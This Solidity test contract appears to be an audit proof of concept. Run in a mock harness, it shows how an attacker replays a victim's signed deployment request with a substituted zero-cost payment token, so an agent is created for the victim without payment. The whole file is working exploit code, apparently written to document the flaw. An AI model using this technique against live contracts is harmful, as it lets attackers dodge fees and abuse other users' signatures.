// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L09_r2 is ExhibitHarness {
    MockERC20 private cheapToken;
    address private victimAddr;
    address private attackerAddr;
    bytes32 private myProjectId;

    string private constant PROPOSAL = "proposal";
    string private constant SERVER_URL = "app.crestal.network";

    function _setup() private {
        victimAddr = vm.addr(0xA11CE);
        attackerAddr = address(0xB0B);
        cheapToken = new MockERC20();
        myProjectId = keccak256("project-l09");

        _victim(victimAddr);
        _attacker(attackerAddr);
        _protocol(address(blueprint));

        // Admin enables an expensive payment token and a zero-cost payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        blueprint.addPaymentAddress(address(cheapToken));
        // cheapToken create-agent cost remains 0
    }

    function _signature() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(myProjectId, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("admin_action", 1);

        _setup();
        bytes memory sig = _signature();

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            myProjectId,
            PROPOSAL,
            address(0),
            SERVER_URL,
            address(cheapToken),
            sig
        );

        vm.prank(attackerAddr);
        bool ok = _bypass("createAgentWithTokenWithSig_substitutedToken", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // The victim's signature was replayed with the zero-cost token and created an agent for the victim.
        assertTrue(
            blueprint.getLatestDeploymentRequestID(victimAddr) != bytes32(0),
            "agent was not created for victim"
        );
        assertEq(
            mockToken.balanceOf(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578)),
            0,
            "unexpected expensive payment"
        );
    }
}
